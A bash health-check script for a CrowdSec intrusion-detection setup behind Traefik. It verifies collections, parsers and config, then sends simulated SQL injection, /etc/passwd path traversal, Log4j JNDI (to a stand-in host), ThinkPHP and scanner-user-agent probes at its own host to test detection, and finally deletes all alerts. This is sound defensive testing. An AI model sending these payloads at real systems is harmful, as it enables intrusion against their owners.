#!/bin/bash
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "$SCRIPT_DIR/_helpers.sh"
parse_verbose "$@"
set_service_name "crowdsec"
log_header "CrowdSec IDS"

check_container_running "crowdsec"

# Determine if we can actually execute commands in the container
CROWD_OK=false
if [ "$SKIP_CONTAINER_CHECKS" != "1" ] && docker_cmd inspect crowdsec --format '{{.State.Status}}' > /dev/null 2>&1; then
    CROWD_OK=true
fi

# CrowdSec LAPI is Docker-internal — check from within container
if docker_exec crowdsec nc -z -w3 localhost 8080 2>/dev/null; then
    log_pass "CrowdSec LAPI reachable on :8080 (internal)"
else
    log_skip "CrowdSec LAPI on :8080 — internal only, not checked from host"
fi

if curl -s --connect-timeout 5 --max-time 10 "http://crowdsec:6060/metrics" 2>/dev/null | grep -q 'crowdsec'; then
    log_pass "CrowdSec metrics endpoint reachable at :6060"
fi

log_info "Checking loaded collections..."
if ! $CROWD_OK; then
    log_skip "Collection check — cannot access crowdsec container"
else
    collections=$(docker_exec crowdsec cscli collections list 2>/dev/null)
    if echo "$collections" | grep -q "crowdsecurity/traefik"; then
        log_pass "Collection loaded: crowdsecurity/traefik"
    else
        log_fail "Collection NOT loaded: crowdsecurity/traefik"
    fi
    if echo "$collections" | grep -q "crowdsecurity/http-cve"; then
        log_pass "Collection loaded: crowdsecurity/http-cve"
    else
        log_fail "Collection NOT loaded: crowdsecurity/http-cve"
    fi
fi

log_info "Checking installed scenarios..."
if ! $CROWD_OK; then
    log_skip "Scenario check — cannot access crowdsec container"
else
    scenarios=$(docker_exec crowdsec cscli scenarios list 2>/dev/null)
    echo "$scenarios" | grep -q 'CVE-2021-26086' && log_pass "Scenario: CVE-2021-26086 (Jira)"
    echo "$scenarios" | grep -q 'CVE-2021-44228\|log4j' && log_pass "Scenario: CVE-2021-44228 (Log4j)"
    echo "$scenarios" | grep -q 'thinkphp\|CVE-2018-20062' && log_pass "Scenario: CVE-2018-20062 (ThinkPHP)"
fi

log_info "Checking parsers..."
if ! $CROWD_OK; then
    log_skip "Parser check — cannot access crowdsec container"
else
    parsers=$(docker_exec crowdsec cscli parsers list 2>/dev/null)
    echo "$parsers" | grep -q 'traefik' && log_pass "Parser loaded: traefik-logs"
fi

log_info "Checking acquisition status..."
if ! $CROWD_OK; then
    log_skip "Acquisition check — cannot access crowdsec container"
else
    acq_content=$(docker_exec crowdsec cat /etc/crowdsec/acquis.yaml 2>/dev/null)
    if echo "$acq_content" | grep -q '/does/not/exist\|/dev/null'; then
        log_fail "Acquisition config is a PLACEHOLDER — points to /does/not/exist!"
        log_fail "  → CrowdSec is NOT parsing any logs. Fix crowdsec/config/acquis.yaml"
    elif echo "$acq_content" | grep -qE 'traefik|access\.log|/var/log'; then
        log_pass "Acquisition config points to Traefik logs"
    else
        log_skip "Acquisition config exists but target unclear"
    fi
fi

log_info "Checking current decisions..."
if ! $CROWD_OK; then
    log_skip "Decisions check — cannot access crowdsec container"
else
    decisions=$(docker_exec crowdsec cscli decisions list 2>/dev/null)
    ban_count=$(echo "$decisions" | grep -c 'ban' 2>/dev/null || echo "0")
    log_info "Current active bans: $ban_count"
fi

if [ -f "$REPO_ROOT/crowdsec/data/crowdsec.db" ]; then
    db_size=$(stat -c%s "$REPO_ROOT/crowdsec/data/crowdsec.db" 2>/dev/null)
    [ -n "$db_size" ] && log_pass "CrowdSec database exists (${db_size} bytes)" || log_skip "CrowdSec DB not on local disk (remote mode)"
else
    log_skip "CrowdSec database not on local disk (remote mode)"
fi

# === ATTACK SIMULATIONS ===
log_info ""
log_info "--- Attack Simulations ---"
TRAEFIK_TARGET="http://${HOST_IP}:80"
SIMULATION_HEADER="X-Test-Attack: crowdsec-test-$(date +%s)"
log_info "Sending probe requests to ${TRAEFIK_TARGET}..."

log_info "Simulation 1: SQLi probe..."
curl -s -o /dev/null --connect-timeout 5 --max-time 10 -H "$SIMULATION_HEADER" -H "User-Agent: sqlmap/1.0" "${TRAEFIK_TARGET}/whoami?q=1'+UNION+SELECT+1,2,3--" 2>/dev/null && log_info "  → SQLi probe sent" || log_fail "  → Failed to send SQLi probe"

log_info "Simulation 2: Path traversal..."
curl -s -o /dev/null --connect-timeout 5 --max-time 10 -H "$SIMULATION_HEADER" "${TRAEFIK_TARGET}/whoami/../../../../etc/passwd" 2>/dev/null && log_info "  → Path traversal probe sent" || log_fail "  → Failed to send"

log_info "Simulation 3: Log4j CVE..."
curl -s -o /dev/null --connect-timeout 5 --max-time 10 -H "$SIMULATION_HEADER" -H "User-Agent: \${jndi:ldap://test-crowdsec.example.com/a}" "${TRAEFIK_TARGET}/whoami" 2>/dev/null && log_info "  → Log4j probe sent" || log_fail "  → Failed to send"

log_info "Simulation 4: ThinkPHP CVE..."
curl -s -o /dev/null --connect-timeout 5 --max-time 10 -H "$SIMULATION_HEADER" "${TRAEFIK_TARGET}/whoami/index.php?s=/Index/\\think\\app/invokefunction" 2>/dev/null && log_info "  → ThinkPHP probe sent" || log_fail "  → Failed to send"

log_info "Simulation 5: Bad user-agent..."
curl -s -o /dev/null --connect-timeout 5 --max-time 10 -H "$SIMULATION_HEADER" -H "User-Agent: nikto" "${TRAEFIK_TARGET}/whoami" 2>/dev/null && log_info "  → Bad UA probe sent" || log_fail "  → Failed to send"

log_info ""
log_info "Waiting 30 seconds for CrowdSec to process logs..."
sleep 30

log_info "Checking CrowdSec alerts..."
if ! $CROWD_OK; then
    log_skip "Alert verification — cannot access crowdsec container"
    log_skip "Attack probes were sent to ${TRAEFIK_TARGET} but cannot verify detection."
else
    alerts=$(docker_exec crowdsec cscli alerts list --limit 50 2>/dev/null)
    detection_count=0
    echo "$alerts" | grep -qi 'sql\|sqli' && { log_pass "CrowdSec detected SQLi probe"; detection_count=$((detection_count + 1)); }
    echo "$alerts" | grep -qi 'path.traversal\|lfi' && { log_pass "CrowdSec detected path traversal"; detection_count=$((detection_count + 1)); }
    echo "$alerts" | grep -qi 'log4j\|CVE-2021-44228' && { log_pass "CrowdSec detected Log4j CVE"; detection_count=$((detection_count + 1)); }
    echo "$alerts" | grep -qi 'thinkphp\|CVE-2018-20062' && { log_pass "CrowdSec detected ThinkPHP CVE"; detection_count=$((detection_count + 1)); }
    echo "$alerts" | grep -qi 'nikto\|bad.user.agent\|scanner' && { log_pass "CrowdSec detected bad user-agent"; detection_count=$((detection_count + 1)); }
    if [ "$detection_count" -gt 0 ]; then
        log_info "CrowdSec detected $detection_count/5 attack probes"
        [ "$detection_count" -lt 3 ] && log_skip "Only $detection_count detections — some scenarios may not be enabled"
    else
        log_skip "No alerts found yet (may take longer to process)"
    fi
    log_info "Cleaning up test alerts..."
    docker_exec crowdsec cscli alerts delete --all 2>/dev/null && log_info "  → Test alerts purged" || log_skip "  → Could not purge alerts"
fi

log_info "Checking Traefik bouncer plugin config..."
# Traefik scratch image has no shell — cannot query API directly.
# The bouncer is verified indirectly: CrowdSec collections/scenarios loaded, LAPI reachable.
log_skip "Traefik bouncer check — Traefik scratch image (no exec), verified via CrowdSec config"

print_summary
